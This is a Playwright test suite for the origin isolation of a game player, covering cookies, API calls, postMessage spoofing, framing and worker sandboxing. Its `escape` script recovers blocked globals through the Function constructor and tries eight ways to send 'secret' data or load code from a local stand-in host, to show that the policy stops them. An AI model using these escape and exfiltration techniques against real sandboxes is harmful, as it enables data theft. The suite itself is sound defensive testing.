/**
 * The published-game player on its own origin: what it can do, and what it cannot reach
 * (specs/2026-12-22-published-game-runtime.md, sections 5.3 and 6).
 *
 * Real: the page's `PlayerFrame` under the policy of `/play`, the player's bundle, the
 * script worker's bundle, and the host's handler with its headers. Two sites on this
 * machine: the page on `localhost`, the player on `127.0.0.1`.
 * Substituted: the rest of the page, the engine, and Cloudflare.
 *
 * Every test that says "nothing got out" has a control in which the same thing does.
 */
import { expect, test as base, type Frame, type Page } from '@playwright/test';
import * as esbuild from 'esbuild';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { buildPlayContentSecurityPolicy } from '../../src/lib/security/csp';

const WEB_ROOT = path.resolve(__dirname, '..', '..');
const requireCjs = createRequire(__filename);
const { buildPlayer } = requireCjs(path.join(WEB_ROOT, 'scripts', 'build-player.cjs')) as {
  buildPlayer(build: string, output: string): Promise<{ directory: string }>;
};
const { bundleScriptWorker } = requireCjs(path.join(WEB_ROOT, 'scripts', 'sandbox-worker-loader.cjs')) as {
  bundleScriptWorker(options: { plugins: esbuild.Plugin[] }): Promise<{ code: string }>;
};

interface World {
  site: string;
  player: string;
  /** Another website. It answers every request, and writes down each one it gets. */
  stranger: { origin: string; received: string[] };
}

const SCENE = { formatVersion: 3, metadata: { name: 'Game' }, entities: [] };

/** Accepts and records every command. */
const ENGINE = `
export default async function () {}
export function init_engine(id) { window.canvasId = id; }
export function set_event_callback() {}
export function handle_command(command, payload) { (window.commands ??= []).push([command, payload]); return { success: true }; }
`;

/** Turns off the list of names that the worker removes, so that only the policy is left to stop a script. */
const withoutRevocation: esbuild.Plugin = {
  name: 'without-revocation',
  setup(build) {
    build.onLoad({ filter: /[\\/]revokeNetworkGlobals\.ts$/ }, () => ({
      loader: 'ts',
      contents: 'export function revokeNetworkGlobals(): void {}\nexport function revokeNetworkGlobalsIfWorker(): boolean { return false; }\n',
    }));
  },
};

const listen = async (server: Server, host: string) => {
  await new Promise<void>((resolve) => { server.listen(0, host, resolve); });
  return (server.address() as AddressInfo).port;
};

const test = base.extend<object, { world: World }>({
  world: [async ({}, use) => {
    const files = await mkdtemp(path.join(tmpdir(), 'player-origin-'));
    await buildPlayer('dev', files);
    const { code } = await bundleScriptWorker({ plugins: [withoutRevocation] });
    for (const build of ['unrevoked', 'control']) {
      await mkdir(path.join(files, build));
      await writeFile(path.join(files, build, 'script-worker.js'), code);
    }
    for (const backend of ['webgpu', 'webgl2']) {
      await mkdir(path.join(files, `engine-pkg-${backend}`));
      await writeFile(path.join(files, `engine-pkg-${backend}`, 'forge_engine.js'), ENGINE);
    }

    const received: string[] = [];
    const strangerServer = createServer((request, response) => {
      received.push(`${request.method} ${request.url}`);
      const script = request.url?.endsWith('.js');
      response.writeHead(200, { 'content-type': script ? 'text/javascript' : 'text/html', 'access-control-allow-origin': '*' });
      response.end(script ? '' : '<!doctype html><title>Another website</title>');
    });
    strangerServer.on('upgrade', (request, socket) => {
      received.push(`UPGRADE ${request.url}`);
      socket.destroy();
    });
    const stranger = { origin: `http://127.0.0.1:${await listen(strangerServer, '127.0.0.1')}`, received };

    // The page. `?player=` says which player it frames.
    const bundle = await esbuild.build({
      stdin: {
        contents: `
          import { createElement } from 'react';
          import { createRoot } from 'react-dom/client';
          import { PlayerFrame } from './src/components/play/PlayerFrame';
          const origin = new URLSearchParams(location.search).get('player');
          window.messages = [];
          createRoot(document.getElementById('root')).render(createElement(PlayerFrame, {
            origin, url: origin + '/dev/index.html', title: 'My game', scene: ${JSON.stringify(SCENE)},
            onMessage: (message) => window.messages.push(message),
          }));`,
        resolveDir: WEB_ROOT,
        loader: 'tsx',
      },
      absWorkingDir: WEB_ROOT, bundle: true, format: 'iife', platform: 'browser', target: 'es2022', jsx: 'automatic', write: false,
      define: {
        'process.env.NODE_ENV': '"production"',
        'process.env.NEXT_PUBLIC_ENGINE_CDN_URL': '""',
        'process.env.NEXT_PUBLIC_ENGINE_VERSION': '""',
      },
    });
    const siteServer = createServer((request, response) => {
      const url = new URL(request.url ?? '/', 'http://localhost');
      if (url.pathname === '/page.js') {
        response.writeHead(200, { 'content-type': 'text/javascript' }).end(bundle.outputFiles[0].text);
        return;
      }
      if (url.pathname.startsWith('/api/')) {
        received.push(`${request.method} site${url.pathname}`);
        response.writeHead(200, { 'access-control-allow-origin': '*' }).end('{}');
        return;
      }
      response.writeHead(200, {
        'content-type': 'text/html',
        'set-cookie': 'readable=yes; Path=/',
        'content-security-policy': buildPlayContentSecurityPolicy({ playerOrigin: url.searchParams.get('player') ?? undefined }),
      }).end('<!doctype html><style>iframe{width:600px;height:400px}</style><div id="root"></div><script src="/page.js"></script>');
    });
    const site = `http://localhost:${await listen(siteServer, 'localhost')}`;

    const { servePlayer } = await import(pathToFileURL(path.join(WEB_ROOT, 'scripts', 'serve-player.mjs')).href) as {
      servePlayer(options: object): Promise<{ origin: string; close(): Promise<void> }>;
    };
    const player = await servePlayer({
      directories: [files],
      siteOrigins: site,
      alter: (pathname: string, headers: Headers) => {
        if (pathname.startsWith('/control/')) headers.delete('content-security-policy');
      },
    });

    await use({ site, player: player.origin, stranger });

    await player.close();
    for (const server of [siteServer, strangerServer]) {
      server.closeAllConnections();
      server.close();
    }
    await rm(files, { recursive: true, force: true });
  }, { scope: 'worker' }],
});

test.beforeEach(({ world }) => { world.stranger.received.length = 0; });

const messages = (page: Page) =>
  page.evaluate(() => (window as unknown as { messages: { type: string; state?: string; reason?: string }[] }).messages);
const states = async (page: Page) => (await messages(page)).filter(({ type }) => type === 'status').map(({ state }) => state);

/** Open the page, and wait until the player has the game. */
async function open(page: Page, { site, player }: World): Promise<Frame> {
  await page.goto(`${site}/play?player=${player}`);
  await expect.poll(() => states(page)).toEqual(['waiting']);
  return page.frames().find((frame) => frame.url().startsWith(player))!;
}

test('plays the game in a frame on the other origin, after a click in the frame', async ({ page, world }) => {
  const problems: string[] = [];
  page.on('console', (message) => { if (message.type() === 'error') problems.push(message.text()); });
  page.on('pageerror', (error) => problems.push(String(error)));
  const frame = await open(page, world);
  expect(await frame.evaluate(() => 'commands' in window)).toBe(false);
  await frame.getByRole('button', { name: 'Click to play' }).click();
  await expect.poll(() => states(page)).toEqual(['waiting', 'loading', 'playing']);

  expect(await frame.evaluate(() => location.origin)).toBe(world.player);
  expect(await frame.evaluate(() => (window as unknown as { commands: unknown }).commands))
    .toEqual([['load_scene', { json: JSON.stringify(SCENE) }], ['play', {}]]);
  await expect(frame.locator('canvas')).toBeFocused();
  expect(problems).toEqual([]);
});

test('has no cookie of ours, and cannot call our API', async ({ page, world }) => {
  const frame = await open(page, world);
  const callApi = (url: string) => fetch(url, { mode: 'no-cors', credentials: 'include' }).then(() => 'sent', () => 'refused');

  // The control: our page has the cookie, and its request arrives.
  expect(await page.evaluate(() => document.cookie)).toBe('readable=yes');
  expect(await page.evaluate(callApi, `${world.site}/api/tokens`)).toBe('sent');
  expect(world.stranger.received).toEqual(['GET site/api/tokens']);

  expect(await frame.evaluate(() => document.cookie)).toBe('');
  expect(await frame.evaluate(callApi, `${world.site}/api/tokens`)).toBe('refused');
  expect(world.stranger.received).toEqual(['GET site/api/tokens']);
  // Nor the page itself.
  expect(await frame.evaluate(() => {
    try {
      return window.parent.document.title;
    } catch (error) {
      return (error as Error).name;
    }
  })).toBe('SecurityError');
});

test('neither side listens to a third', async ({ page, world }) => {
  const frame = await open(page, world);
  const before = await messages(page);
  // A third window that has a handle on both. It even has our page's origin, so only the
  // check of the window can refuse it. The checks of the origin are in the unit tests,
  // because the page's policy lets no other origin into a frame here.
  await page.evaluate(() => {
    const third = document.createElement('iframe');
    third.srcdoc = '<!doctype html>';
    third.setAttribute('sandbox', 'allow-scripts allow-same-origin');
    document.body.append(third);
  });
  const third = await expect.poll(() => page.frames().length).toBe(3).then(() => page.frames().at(-1)!);
  await third.evaluate(() => {
    const channel = 'spawnforge-player/1';
    window.parent.postMessage({ channel, type: 'status', state: 'failed', reason: 'Sign in again' }, '*');
    window.parent.frames[0].postMessage({ channel, type: 'stop' }, '*');
  });
  // Unknown types from the right windows.
  await page.evaluate((player) => window.frames[0].postMessage({ channel: 'spawnforge-player/1', type: 'navigate' }, player), world.player);
  await frame.evaluate(() => window.parent.postMessage({ channel: 'spawnforge-player/1', type: 'navigate' }, '*'));
  await page.waitForTimeout(300);
  expect(await messages(page)).toEqual(before);

  // The control: the same `stop` from the page is obeyed.
  await page.evaluate((player) => window.frames[0].postMessage({ channel: 'spawnforge-player/1', type: 'stop' }, player), world.player);
  await expect.poll(() => states(page)).toEqual(['waiting', 'ended']);
});

test('no other website can frame it', async ({ page, world }) => {
  const frameIt = async () => {
    await page.evaluate((url) => {
      const heard: unknown[] = [];
      (window as unknown as { heard: unknown[] }).heard = heard;
      window.addEventListener('message', ({ data }) => heard.push(data));
      const frame = document.createElement('iframe');
      frame.src = url;
      document.body.append(frame);
    }, `${world.player}/dev/index.html`);
    await page.waitForTimeout(1500);
    return page.evaluate(() => (window as unknown as { heard: { type?: string }[] }).heard.map(({ type }) => type));
  };
  await page.goto(`${world.stranger.origin}/`);
  expect(await frameIt()).toEqual([]);
  // The control: our own page, with the same code, hears it.
  await page.goto(`${world.site}/play?player=${world.player}`);
  expect(await frameIt()).toContain('ready');
});

test('a player that cannot be reached is reported', async ({ page, world }) => {
  await page.clock.install();
  // A port that was free a moment ago, on the player's host.
  const probe = createServer();
  const port = await listen(probe, '127.0.0.1');
  await new Promise((resolve) => { probe.close(resolve); });
  await page.goto(`${world.site}/play?player=http://127.0.0.1:${port}`);
  await expect(page.getByRole('status')).toHaveText('Loading game...');
  await page.clock.fastForward(21_000);
  await expect.poll(() => messages(page)).toEqual([
    { type: 'status', state: 'failed', reason: expect.stringContaining('could not be reached') },
  ]);
});

/** Uses every way out of a worker that a script has, after it escapes the hiding of names. */
const escape = (target: string) => `
function onStart() {
  var F = (0).constructor.constructor;
  var T = ${JSON.stringify(target)};
  forge.log('fetch is a ' + typeof F('return fetch')());
  function events(open) { return function () { return new Promise(open); }; }
  var ways = {
    fetch: function () { return F('return fetch')()(T + '/fetch', { mode: 'no-cors', method: 'POST', body: 'secret' }); },
    beacon: function () { return F('return fetch')()(T + '/keepalive', { mode: 'no-cors', keepalive: true }); },
    module: function () { return F('u', 'return import(u)')(T + '/module.js'); },
    importScripts: function () { return F('return importScripts')()(T + '/classic.js'); },
    xhr: events(function (yes, no) { var X = F('return XMLHttpRequest')(); var x = new X(); x.open('GET', T + '/xhr'); x.onload = yes; x.onerror = no; x.send(); }),
    socket: events(function (yes, no) { var W = F('return WebSocket')(); var s = new W(T.replace('http', 'ws') + '/socket'); s.onopen = yes; s.onerror = no; }),
    events: events(function (yes, no) { var E = F('return EventSource')(); var s = new E(T + '/events'); s.onopen = yes; s.onerror = function () { s.close(); no(); }; }),
    nested: events(function (yes, no) {
      var W = F('return Worker')(); var B = F('return Blob')(); var U = F('return URL')();
      var w = new W(U.createObjectURL(new B(['fetch(' + JSON.stringify(T + '/nested') + ',{mode:"no-cors"}).then(function(){postMessage(1)},function(){postMessage(0)})'])));
      w.onmessage = function (e) { e.data ? yes() : no(); }; w.onerror = no;
    }),
  };
  var names = Object.keys(ways);
  Promise.all(names.map(function (name) {
    return new Promise(function (yes, no) { setTimeout(no, 5000); try { Promise.resolve(ways[name]()).then(yes, no); } catch (e) { no(e); } })
      .then(function () { return name + ' yes'; }, function () { return name + ' no'; });
  })).then(function (results) { forge.log('done ' + results.join(', ')); });
}`;

/** Start the worker of `build` in the player's frame, and return what its script logs. */
const runScript = (frame: Frame, build: string, source: string) => frame.evaluate(({ url, script }) =>
  new Promise<string[]>((resolve) => {
    const logs: string[] = [];
    const worker = new Worker(url);
    const finish = () => { worker.terminate(); resolve(logs); };
    worker.onerror = (event) => { logs.push(`worker error: ${event.message}`); finish(); };
    worker.onmessage = ({ data }) => {
      if (data.type !== 'log' && data.type !== 'error') return;
      logs.push(String(data.message));
      if (String(data.message).startsWith('done')) finish();
    };
    worker.postMessage({
      type: 'init', scripts: [{ entityId: 'a', enabled: true, source: script }], entities: {}, entityInfos: {},
      inputState: { pressed: {}, justPressed: {}, justReleased: {}, axes: {} },
    });
    setTimeout(finish, 15_000);
  }), { url: `/${build}/script-worker.js`, script: source });

test('a script that escapes cannot send anything, because of the worker\'s own policy', async ({ page, world }) => {
  const frame = await open(page, world);

  // The control: the same worker and script, served without the policy. The test can see a leak.
  const leaked = await runScript(frame, 'control', escape(world.stranger.origin));
  expect(leaked[0]).toBe('fetch is a function');
  expect(leaked.at(-1)).toMatch(/^done /);
  expect([...new Set(world.stranger.received)].sort()).toEqual([
    'GET /classic.js', 'GET /events', 'GET /keepalive', 'GET /module.js', 'GET /nested', 'GET /xhr', 'POST /fetch', 'UPGRADE /socket',
  ]);

  world.stranger.received.length = 0;
  const locked = await runScript(frame, 'unrevoked', escape(world.stranger.origin));
  // It ran, it escaped, and it tried everything.
  expect(locked[0]).toBe('fetch is a function');
  expect(locked.at(-1)).toMatch(/^done (\w+ no(, )?){8}$/);
  await page.waitForTimeout(500);
  expect(world.stranger.received).toEqual([]);
});

test('a script that never ends does not stop the frame, which can end it', async ({ page, world }) => {
  const frame = await open(page, world);
  const answered = await frame.evaluate(() => new Promise<boolean>((resolve) => {
    const worker = new Worker('/dev/script-worker.js');
    worker.postMessage({
      type: 'init', scripts: [{ entityId: 'a', enabled: true, source: 'function onStart() { (0).constructor.constructor("for(;;);")(); }' }],
      entities: {}, entityInfos: {}, inputState: { pressed: {}, justPressed: {}, justReleased: {}, axes: {} },
    });
    setTimeout(() => { worker.terminate(); resolve(true); }, 1000);
  }));
  expect(answered).toBe(true);
  await expect(frame.getByRole('button', { name: 'Click to play' })).toBeEnabled();
});
